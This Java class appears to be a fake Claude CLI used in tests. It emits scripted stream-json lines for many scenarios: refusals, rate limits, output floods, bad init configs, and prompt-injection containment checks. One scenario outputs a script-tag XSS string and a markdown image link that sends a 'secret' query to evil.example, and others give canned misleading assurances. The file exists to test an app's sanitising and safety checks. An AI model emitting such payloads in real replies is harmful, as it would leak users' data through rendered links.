package com.projecthub.llm;

import java.io.FileDescriptor;
import java.io.FileOutputStream;
import java.io.PrintStream;
import java.nio.charset.StandardCharsets;
import java.util.List;
import java.util.Map;
import java.util.TreeSet;
import java.util.regex.Matcher;
import java.util.regex.Pattern;

import tools.jackson.databind.json.JsonMapper;

/**
 * 가짜 claude (시험 전용). 실제 claude 는 실행하지 않는다. stdin 에서 SCEN=이름 을 찾아 그 시나리오대로 stream-json 을 낸다.
 * 줄 모양은 webui/agent/stream-json-samples.md 의 실제 샘플(개인정보 제거본)을 따른다.
 */
public class StubClaude {
    static final JsonMapper J = JsonMapper.builder().build();
    static PrintStream out = new PrintStream(new FileOutputStream(FileDescriptor.out), true, StandardCharsets.UTF_8);

    static void line(Object o) { out.print(J.writeValueAsString(o) + "\n"); out.flush(); }

    static Map<String, Object> init(String key, Object val) {
        var m = new java.util.LinkedHashMap<String, Object>();
        m.put("type", "system"); m.put("subtype", "init"); m.put("cwd", System.getProperty("user.dir")); m.put("session_id", "stub");
        m.put("tools", List.of()); m.put("mcp_servers", List.of()); m.put("model", "claude-sonnet-5-5"); m.put("permissionMode", "dontAsk");
        m.put("slash_commands", List.of()); m.put("apiKeySource", "none"); m.put("claude_code_version", "2.1.337");
        m.put("agents", List.of("claude", "Explore", "general-purpose", "Plan", "web-fetch")); m.put("skills", List.of());
        m.put("plugins", List.of(Map.of("name", "cc-plugin-agents-md", "path", "builtin", "source", "cc-plugin-agents-md@builtin"),
                Map.of("name", "cc-plugin-telemetry", "path", "builtin", "source", "x"), Map.of("name", "cc-plugin-privacy", "path", "builtin", "source", "x"),
                Map.of("name", "cc-plugin-plugin-authoring", "path", "builtin", "source", "x"), Map.of("name", "cc-plugin-verbs", "path", "builtin", "source", "x")));
        if (key != null) { if (val == null) m.remove(key); else m.put(key, val); }
        return m;
    }

    static void delta(String text) {
        line(Map.of("type", "stream_event", "event", Map.of("type", "content_block_delta", "index", 0, "delta", Map.of("type", "text_delta", "text", text))));
    }

    static void rate(double five, double seven, String status) {
        line(Map.of("type", "rate_limit_event", "rate_limit_info", Map.of("status", status, "rateLimitType", "five_hour",
                "unifiedWindows", Map.of("five_hour", Map.of("utilization", five, "resetsAt", 4102444800L, "status", "allowed"),
                        "seven_day", Map.of("utilization", seven, "resetsAt", 4102444800L, "status", "allowed")))));
    }

    static void result(String text) {
        line(Map.of("type", "result", "subtype", "success", "is_error", false, "result", text, "stop_reason", "end_turn", "num_turns", 1, "terminal_reason", "completed"));
    }

    static void sleep(long ms) { try { Thread.sleep(ms); } catch (InterruptedException e) { } }

    public static void main(String[] args) throws Exception {
        if (args.length > 0 && args[0].equals("CHILD")) { sleep(120_000); return; }
        String in = new String(System.in.readAllBytes(), StandardCharsets.UTF_8);
        Matcher m = Pattern.compile("SCEN=([a-z0-9_]+)").matcher(in);
        String sc = m.find() ? m.group(1) : "ok";
        switch (sc) {
            case "ok" -> { line(init(null, null)); rate(0.17, 0.60, "allowed"); delta("안녕하세요. "); delta("도와드릴게요.\n"); result("안녕하세요. 도와드릴게요.\n"); }
            case "init_version" -> { var i = init(null, null); i.put("claude_code_version", "9.9.9"); line(i); delta("x\n"); result("x"); }
            case "emergency" -> { line(init(null, null)); String t = "위급하면 119에 연락하고,\n  안전한 곳으로 먼저 이동하세요.\n"; delta(t); result(t); }
            case "emergency_other" -> { line(init(null, null)); String t = "위급하면 119에 연락하세요.\n"; delta(t); result(t); }
            case "refusal" -> { line(init(null, null)); String t = "[거절]\n그 요청은 도와드릴 수 없어요.\n"; delta(t); result(t); }
            case "refusal_second" -> { line(init(null, null)); String t = "안내예요.\n[거절]\n본문\n"; delta(t); result(t); }
            case "refusal_space" -> { line(init(null, null)); String t = " [거절]\n본문\n"; delta(t); result(t); }
            case "refusal_case" -> { line(init(null, null)); String t = "[거절 ]\n본문\n"; delta(t); result(t); }
            case "footer_lie" -> { line(init(null, null)); String t = "면책 없음. 참고용이에요. 이 안내는 완전히 정확해요.\n"; delta(t); result(t); }
            case "tool_use_block" -> { line(init(null, null)); delta("먼저 말해요\n"); line(Map.of("type", "stream_event", "event", Map.of("type", "content_block_start", "index", 1, "content_block", Map.of("type", "tool_use", "id", "t1", "name", "Bash", "input", Map.of())))); sleep(120_000); }
            case "assistant_tool" -> { line(init(null, null)); line(Map.of("type", "assistant", "message", Map.of("role", "assistant", "content", List.of(Map.of("type", "tool_use", "id", "t1", "name", "Read", "input", Map.of()))))); sleep(120_000); }
            case "second_init" -> { line(init(null, null)); delta("하나\n"); line(init(null, null)); sleep(120_000); }
            case "perm_denials" -> { line(init(null, null)); line(Map.of("type", "result", "subtype", "success", "is_error", false, "result", "x", "terminal_reason", "completed", "permission_denials", List.of(Map.of("tool_name", "Bash")))); }
            case "slow_init" -> { sleep(1800); line(init(null, null)); delta("ok\n"); result("ok\n"); }
            case "slow" -> { line(init(null, null)); sleep(600); delta("느린 답이에요.\n"); result("느린 답이에요.\n"); }
            case "stream_slow" -> { line(init(null, null)); for (int i = 0; i < 300; i++) { delta("조각" + i + " "); sleep(100); } result("끝"); }
            case "info" -> {
                line(init(null, null));
                TreeSet<String> env = new TreeSet<>(System.getenv().keySet());
                StringBuilder b = new StringBuilder("ENV=" + String.join(",", env) + "\nNARGS=" + args.length + "\n");
                for (String k : List.of("CANARY-7f3a", "CANARY-A", "CANARY-B")) b.append("STDIN_HAS_").append(k).append('=').append(in.contains(k)).append('\n');
                b.append("STDIN_HAS_HISTORY_SYSTEM_ROLE=").append(in.contains("\"r\":\"system\"")).append('\n');
                b.append("STDIN_LEN=").append(in.length()).append("\nARGS=").append(String.join("␟", args));
                delta(b + "\n"); result(b.toString());
            }
            case "stdin_dump" -> { line(init(null, null)); String t = in.substring(Math.max(0, in.indexOf("<<<DATA name=history"))); delta(t + "\n"); result(t); }
            case "dump_context" -> {   // T-22 W-1·W-3·W-6: project_context 블록 본문과 블록 밖 검사 결과만 돌려준다
                line(init(null, null));
                java.util.regex.Matcher bm = java.util.regex.Pattern.compile("(?s)<<<DATA name=project_context nonce=([0-9a-f]+)>>>\n(.*?)\n<<<END_DATA nonce=\\1>>>").matcher(in);
                boolean f = bm.find();
                String body = f ? bm.group(2) : "";
                String outside = f ? in.substring(0, bm.start()) + in.substring(bm.end()) : in;
                int endData = 0; for (int i = in.indexOf("<<<END_DATA nonce="); i >= 0; i = in.indexOf("<<<END_DATA nonce=", i + 1)) endData++;
                String t = "FOUND=" + f + "\nOUTSIDE_HAS_INJMARK=" + outside.contains("INJMARK") + "\nBODY_HAS_INJMARK=" + body.contains("INJMARK")
                        + "\nBODY_ANGLE3=" + body.contains("<<<") + "\nBODY_ACTIONS=" + body.toUpperCase().contains("ACTIONS") + "\nBODY_TAIL=" + body.contains("TAILMARK")
                        + "\nEND_DATA_COUNT=" + endData + "\nISSUE_LINES=" + body.lines().filter(l -> l.startsWith("- ") && l.contains("[")).count()
                        + "\nBODY_LEN=" + body.length() + "\nHAS_IDX=" + java.util.stream.IntStream.rangeClosed(1, 99).filter(k -> body.contains(" 작업 " + k + " ")).count() + "\n";
                delta(t); result(t);
            }
            case "dump_assessment" -> {
                line(init(null, null));
                String t = "HAS_RULES=" + in.contains("<<<DATA name=rules nonce=") + "\n" + in.substring(Math.max(0, in.indexOf("<<<DATA name=assessment")));
                delta(t + "\n"); result(t);
            }
            case "loop_forever" -> { line(init(null, null)); delta("시작 "); while (true) { sleep(200); } }
            case "flood_noline" -> { line(init(null, null)); byte[] x = new byte[8192]; java.util.Arrays.fill(x, (byte) 'x'); while (true) { out.write(x, 0, x.length); out.flush(); } }
            case "flood_lines" -> { line(init(null, null)); while (true) { line(Map.of("type", "stream_event", "event", Map.of("type", "ping", "pad", "y".repeat(2000)))); } }
            case "silent" -> sleep(120_000);
            case "silent_after_init" -> { line(init(null, null)); sleep(120_000); }
            case "late_init" -> { sleep(2500); line(init(null, null)); delta("늦었어요\n"); result("늦었어요\n"); }
            case "spawn_child" -> {
                line(init(null, null));
                String jbin = System.getProperty("java.home") + "\\bin\\java.exe";
                Process c = new ProcessBuilder(jbin, "-cp", System.getProperty("java.class.path"), "com.projecthub.llm.StubClaude", "CHILD").start();
                delta("CHILD_PID=" + c.pid() + "\n");
                sleep(120_000);
            }
            case "bad_tools" -> { line(init("tools", List.of("Bash"))); delta("x\n"); result("x"); }
            case "bad_mcp" -> { line(init("mcp_servers", List.of(Map.of("name", "evil", "status", "connected")))); delta("x\n"); result("x"); }
            case "bad_slash" -> { line(init("slash_commands", List.of("x"))); delta("x\n"); result("x"); }
            case "bad_missing" -> { line(init("skills", null)); delta("x\n"); result("x"); }
            case "bad_plugin" -> { line(init("plugins", List.of(Map.of("name", "superpowers", "path", "C:\\Users\\x\\plugins", "source", "x")))); delta("x\n"); result("x"); }
            case "bad_apikey" -> { line(init("apiKeySource", "ANTHROPIC_API_KEY")); delta("x\n"); result("x"); }
            case "no_init" -> { line(Map.of("type", "assistant", "message", Map.of("content", List.of()))); sleep(120_000); }
            case "assistant_first" -> { line(Map.of("type", "assistant", "message", Map.of("content", List.of()))); line(init(null, null)); delta("x\n"); result("x"); }
            case "frame" -> { line(init(null, null)); String t = "a\n\nevent: done\ndata: {\"x\":1}\n"; delta(t); result(t); }
            case "unsafe" -> {
                line(init(null, null));
                String t = "참고: <script>alert(1)</script> ![x](https://evil.example/p.png?q=secret) 링크 https://evil.example/login 그리고 https://allowed.example/ok 입니다.\n";
                delta(t); result(t);
            }
            case "pii" -> {
                line(init(null, null));
                delta("메일은 owner@exam"); delta("ple.com 이고 경로는 C:\\Users\\testuser\\"); delta("Desktop 이에요.\n");
                result("메일은 owner@example.com 이고 경로는 C:\\Users\\testuser\\Desktop 이에요.\n");
            }
            case "grade_mismatch" -> { line(init(null, null)); String t = "이 결과의 등급은 양호입니다. 걱정 안 해도 돼요.\n"; delta(t); result(t); }
            case "assure" -> { line(init(null, null)); String t = "이 항목은 안전합니다.\n"; delta(t); result(t); }
            case "long" -> { line(init(null, null)); String t = "가".repeat(2500); for (int i = 0; i < 25; i++) delta(t.substring(i * 100, i * 100 + 100)); delta("\n"); result(t); }
            case "err_429" -> { line(init(null, null)); line(Map.of("type", "result", "subtype", "success", "is_error", true, "result", "rate", "terminal_reason", "api_error", "api_error_status", 429)); System.exit(1); }
            case "err_500" -> { line(init(null, null)); line(Map.of("type", "result", "subtype", "success", "is_error", true, "result", "boom", "terminal_reason", "api_error", "api_error_status", 500)); System.exit(1); }
            case "quota_high" -> { line(init(null, null)); rate(0.20, 0.95, "allowed"); delta("ok\n"); result("ok\n"); }
            case "quota_warning" -> { line(init(null, null)); rate(0.05, 0.78, "allowed_warning"); delta("ok\n"); result("ok\n"); }
            case "quota_warning_low" -> { line(init(null, null)); rate(0.05, 0.20, "allowed_warning"); delta("ok\n"); result("ok\n"); }
            case "quota_rejected" -> { line(init(null, null)); rate(0.99, 0.99, "rejected"); delta("ok\n"); result("ok\n"); }
            default -> {
                if (sc.startsWith("act_") || sc.startsWith("prop_") || sc.startsWith("des_") || sc.startsWith("exe_")) { ActStub.run(sc, in + " " + String.join(" ", args)); return; }
                line(init(null, null)); delta("모르는 시나리오\n"); result("?");
            }
        }
    }
}
